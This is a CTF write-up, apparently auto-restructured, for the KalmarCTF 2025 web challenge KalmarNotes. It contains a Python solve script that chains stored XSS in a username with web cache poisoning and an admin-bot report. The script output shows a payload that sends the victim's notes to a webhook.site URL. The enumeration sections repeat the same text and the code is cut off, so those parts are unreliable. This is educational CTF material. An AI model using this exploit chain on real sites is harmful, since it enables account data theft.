# KalmarNotes

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-69C34A0B5A55FF66`
> Repository: siunam321/CTF-Writeups
> Original path: KalmarCTF-2025/web/KalmarNotes/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/KalmarCTF-2025/web/KalmarNotes/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** KalmarCTF 2025
**Difficulty:** 

## Description

Solved by: @siunam 51 solves / 197 points Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Concept

Solved by: @siunam 51 solves / 197 points Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for KalmarNotes and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

python, file, docker

## Phases

### enumeration: Enumeration

Index page: In here, we can create different notes, but we'll need to register a new account first: and then login to our new account: Let's create a new note via the "New Note" link! After creating that note, we'll be redirected to the home page: We can then view our note in the short or long version: Short version: Long version: In both version, we can delete the note by clicking the "Delete" button. With that said, let's read this web application's source code to have a better understanding o

```python
@app.route('/api/note/', methods=['DELETE'])
@authenticated_only
def api_delete_note(note_id):
    success = db.delete_note_by_id(note_id, session.get('user_id'))
    if success:
        return jsonify({'message': 'Note deleted successfully'})
    else:
        return jsonify({'error': 'Note deletion failed'}), 400
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/KalmarCTF-2025/web/KalmarNotes)-[2025.03.11|15:34:20(HKT)]
└> file kalmarnotes.zip 
kalmarnotes.zip: Zip archive data, at least v2.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/KalmarCTF-2025/web/KalmarNotes)-[2025.03.11|15:34:21(HKT)]
└> unzip kalmarnotes.zip 
Archive:  kalmarnotes.zip
   creating: kalmarnotes/
  inflating: kalmarnotes/requirements.txt  
  inflating: kalmarnotes/Dockerfile  
  inflating: __MACOSX/kalmarnotes/._Dockerfile  
  inflating: kalmarnotes/default.vcl  
  inflating: kalmarnotes/supervisord.conf  
  inflating: kalmarnotes/docker-compose.yml  
  [...]
  inflating: kalmarnotes/src/templates/view_note_long.html  
  inflating: kalmarnotes/src/templates/new_note.html  
  inflating: kalmarnotes/src/templates/view_note_short.html
...
import sqlite3
[...]
class Database:
    [...]
    def _initialize_db(self):
            with closing(self.connect_db()) as db:
                with db as conn:
                    [...]
                    flag = os.getenv('FLAG', 'default_flag')
                    [...]
                    random_large_id = random.randint(1, 100000000000)
                    conn.execute('''

### enumeration: Enumeration (command 2)

Index page: In here, we can create different notes, but we'll need to register a new account first: and then login to our new account: Let's create a new note via the "New Note" link! After creating that note, we'll be redirected to the home page: We can then view our note in the short or long version: Short version: Long version: In both version, we can delete the note by clicking the "Delete" button. With that said, let's read this web application's source code to have a better understanding o

```python
@app.route('/api/register', methods=['POST'])
def api_create_user():
    data = request.get_json()
    username = data.get('username')
    password = <REDACTED_SECRET>'password')
    password_hashed = hashlib.sha256(password.encode()).hexdigest()
    
    user = db.create_new_user(username, password_hashed)
    if user:
        return jsonify({'message': 'User created successfully'})
    else:
        return jsonify({'error': 'User creation failed'}), 400
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/KalmarCTF-2025/web/KalmarNotes)-[2025.03.11|15:34:20(HKT)]
└> file kalmarnotes.zip 
kalmarnotes.zip: Zip archive data, at least v2.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/KalmarCTF-2025/web/KalmarNotes)-[2025.03.11|15:34:21(HKT)]
└> unzip kalmarnotes.zip 
Archive:  kalmarnotes.zip
   creating: kalmarnotes/
  inflating: kalmarnotes/requirements.txt  
  inflating: kalmarnotes/Dockerfile  
  inflating: __MACOSX/kalmarnotes/._Dockerfile  
  inflating: kalmarnotes/default.vcl  
  inflating: kalmarnotes/supervisord.conf  
  inflating: kalmarnotes/docker-compose.yml  
  [...]
  inflating: kalmarnotes/src/templates/view_note_long.html  
  inflating: kalmarnotes/src/templates/new_note.html  
  inflating: kalmarnotes/src/templates/view_note_short.html
...
import sqlite3
[...]
class Database:
    [...]
    def _initialize_db(self):
            with closing(self.connect_db()) as db:
                with db as conn:
                    [...]
                    flag = os.getenv('FLAG', 'default_flag')
                    [...]
                    random_large_id = random.randint(1, 100000000000)
                    conn.execute('''

### enumeration: Enumeration (command 3)

Index page: In here, we can create different notes, but we'll need to register a new account first: and then login to our new account: Let's create a new note via the "New Note" link! After creating that note, we'll be redirected to the home page: We can then view our note in the short or long version: Short version: Long version: In both version, we can delete the note by clicking the "Delete" button. With that said, let's read this web application's source code to have a better understanding o

```python
class Database:
    def create_new_user(self, username, password):
        try:
            with closing(self.connect_db()) as db:
                with db as conn:
                    cursor = conn.execute('''
                        INSERT INTO users (username, password)
                        VALUES (?, ?)
                    ''', (username, password))
                    return {'id': cursor.lastrowid, 'username': username}
        except Exception as e:
            print(f"Error creating user: {e}")
            return None
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/KalmarCTF-2025/web/KalmarNotes)-[2025.03.11|15:34:20(HKT)]
└> file kalmarnotes.zip 
kalmarnotes.zip: Zip archive data, at least v2.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/KalmarCTF-2025/web/KalmarNotes)-[2025.03.11|15:34:21(HKT)]
└> unzip kalmarnotes.zip 
Archive:  kalmarnotes.zip
   creating: kalmarnotes/
  inflating: kalmarnotes/requirements.txt  
  inflating: kalmarnotes/Dockerfile  
  inflating: __MACOSX/kalmarnotes/._Dockerfile  
  inflating: kalmarnotes/default.vcl  
  inflating: kalmarnotes/supervisord.conf  
  inflating: kalmarnotes/docker-compose.yml  
  [...]
  inflating: kalmarnotes/src/templates/view_note_long.html  
  inflating: kalmarnotes/src/templates/new_note.html  
  inflating: kalmarnotes/src/templates/view_note_short.html
...
import sqlite3
[...]
class Database:
    [...]
    def _initialize_db(self):
            with closing(self.connect_db()) as db:
                with db as conn:
                    [...]
                    flag = os.getenv('FLAG', 'default_flag')
                    [...]
                    random_large_id = random.randint(1, 100000000000)
                    conn.execute('''

### exploitation: Exploitation

Armed with above information, we can read the flag note's content via the following steps: 1. Register a new user with our XSS payload in the username 2. Create a new note 3. Cache poisoning the note (Make sure cache is hit) 4. Report the poisoned note to the admin bot To automate the above step, I've written the following Python solve script: solve.py Flag: <REDACTED_FLAG>

```python
#!/usr/bin/env python3
import requests
import random
from string import ascii_letters

class Solver:
    def __init__(self, baseUrl):
        self.baseUrl = baseUrl
        self.session = requests.session()
        self.isLocal = False
        self.RANDOM_PASSWORD = Solver.generateRandomString(10)
        self.REGISTER_ENDPOINT = '/api/register'
        self.LOGIN_ENDPOINT = '/api/login'
        self.CREATE_NEW_NOTE_ENDPOINT = '/api/note/new'
        self.GET_ALL_NOTES_ENDPOINT = '/api/notes'
        self.VIEW_NOTE_ENDPOINT = '/note'
        self.LONG_NOTE_TYPE = 'long'
        self.CACHE_EXTENSIONS = {
            'js': '.js',
            'css': '.css',
            'png': '.png',
            'gif': '.gif'
        }
        self.TARGET_CACHE_AGE = 5
        self.REPORT_ENDPOINT = '/api/report'

    def generateRandomString(length):
        return ''.join(random.choice(ascii_letters) for i in range(length))

    def register(self, xssPayload):
        data = {
            'username': xssPayload,
            'password': self.RANDOM_PASSWORD
        }
        print(f'[*] Registering new user with username "{data["username"]}" | Password: <REDACTED_SECRET>"password"]}"')

        response = self.session.post(f'{self.baseUrl}{self.REGISTER_ENDPOINT}', json=data)
        if response.status_code != 200:
            print('[-] Unable to register a new user')
            exit(0)
        print('[+] Registered a new user')

    def login(self, xssPayload):
        data = {
            'username': xssPayload,
            'password': self.RANDOM_PASSWORD
        }
        print(f'[*] Loggin user "{data["username"]}"')

        response = self.session.post(f'{self.baseUrl}{self.LOGIN_ENDPOINT}', json=data)
        if response.status_code != 200:
            print('[-] Unable to login to that user')
            exit(0)
        print('[+] Registered a new user')

    def createNewNote(self, title='foo', content='bar'):
        data = {
            'title': title,
            'content': content
        }
        print('[*] Creating a new note')

        response = self.session.post(f'{self.baseUrl}{self.CREATE_NEW_NOTE_ENDPOINT}', json=data)
        if response.status_code != 200:
            print('[-] Unable to create a new note')
            exit(0)

        print('[+] Created a new note')

    def getRandomNoteId(self):
        print('[*] Getting a random note ID')
        response = self.session.get(f'{self.baseUrl}{self.GET_ALL_NOTES_ENDPOINT}')
        if response.status_code != 200:
            print('[-] Unable to get a random note ID')
            exit(0)

        # just get the first note, we don't care about which note that we are 
        # gonna do cache poisoning
        randomNoteId = str(response.json()['notes'][0]['id'])
        print(f'[+] Random note ID: {randomNoteId}')
        return randomNoteId

    def cachePoisoning(self, noteId, cacheExtension='js'):
        print(f'[*] Poisoning note ID {noteId}')
        cacheHitNumber = 0
        url = str()
        for _ in range(11):
            url = f'{self.baseUrl}{self.VIEW_NOTE_ENDPOINT}/{noteId}/{self.LONG_NOTE_TYPE}?{self.CACHE_EXTENSIONS[cacheExtension]}'
            response = self.session.get(url)
            
            cacheHitNumber = int(response.headers['X-Cache-Hits'])
            print(f'[*] Current cache hits: {cacheHitNumber}', end='\r')

            if cacheHitNumber == self.TARGET_CACHE_AGE:
                break

        if cacheHitNumber == 0:
            print(f'\n[-] Unable to poison note ID {noteId}')
            exit(0)

        print(f'\n[+] Note ID {noteId} is now poisoned with age {cacheHitNumber}! URL: {url}')
        return url

    def reportToAdminBot(self, poisonedUrl):
        data = {
            'url': poisonedUrl
        }
        print(f'[*] Reporting to the admin bot with URL: {data["url"]}')
        response = requests.post(f'{self.baseUrl}{self.REPORT_ENDPOINT}', json=data)
        if response.status_code != 200:
            print('[-] Unable to report the URL to the admin bot')
            exit(0)

        print('[+] Reported to the admin bot. Check your exfiltrated attacker server to see if there\'s any new request.')

    def solve(self, xssPayload, isPayloadAppendRandomUsername=True):
        if 'localhost' in self.baseUrl:
            self.isLocal = True

        # avoid keep registering with the exact same username
        if isPayloadAppendRandomUsername:
            xssPayload += Solver.generateRandomString(10)

        self.register(xssPayload)
        self.login(xssPayload)
        self.createNewNote()
        randomNoteId = self.getRandomNoteId()

        poisonedUrl = self.cachePoisoning(randomNoteId)
        self.reportToAdminBot(poisonedUrl)

if __name__ == '__main__':
    # baseUrl = 'http://localhost' # for local testing
    baseUrl = 'https://42582f7d651545634d8c119d86d4ad62-49590.inst1.chal-kalmarc.tf'
    solver = Solver(baseUrl)
    
    xssPayload = 'fetch(`/api/notes`).then(response => response
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/KalmarCTF-2025/web/KalmarNotes)-[2025.03.11|18:33:05(HKT)]
└> python3 solve.py
[*] Registering new user with username "fetch(`/api/notes`).then(response => response.json()).then(jsonResponse => fetch(`//webhook.site/638a21c2-2009-4d8e-99f6-ca9e3c3e8a69?notes=${JSON.stringify(jsonResponse)}`))vzLQlyMhWM" | Password: <REDACTED_SECRET>"
[+] Registered a new user
[*] Loggin user "fetch(`/api/notes`).then(response => response.json()).then(jsonResponse => fetch(`//webhook.site/638a21c2-2009-4d8e-99f6-ca9e3c3e8a69?notes=${JSON.stringify(jsonResponse)}`))vzLQlyMhWM"
[+] Registered a new user
[*] Creating a new note
[+] Created a new note
[*] Getting a random note ID
[+] Random note ID: 126054782064
[*] Poisoning note ID 126054782064
[*] Current cache hits: 5
[+] Note ID 126054782064 is now poisoned with age 5! URL: https://42582f7d651545634d8c119d86d4ad62-49590.inst1.chal-kalmarc.tf/note/126054782064/long?.js
[*] Reporting to the admin bot w

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `KalmarCTF-2025/web/KalmarNotes/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/KalmarCTF-2025/web/KalmarNotes/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
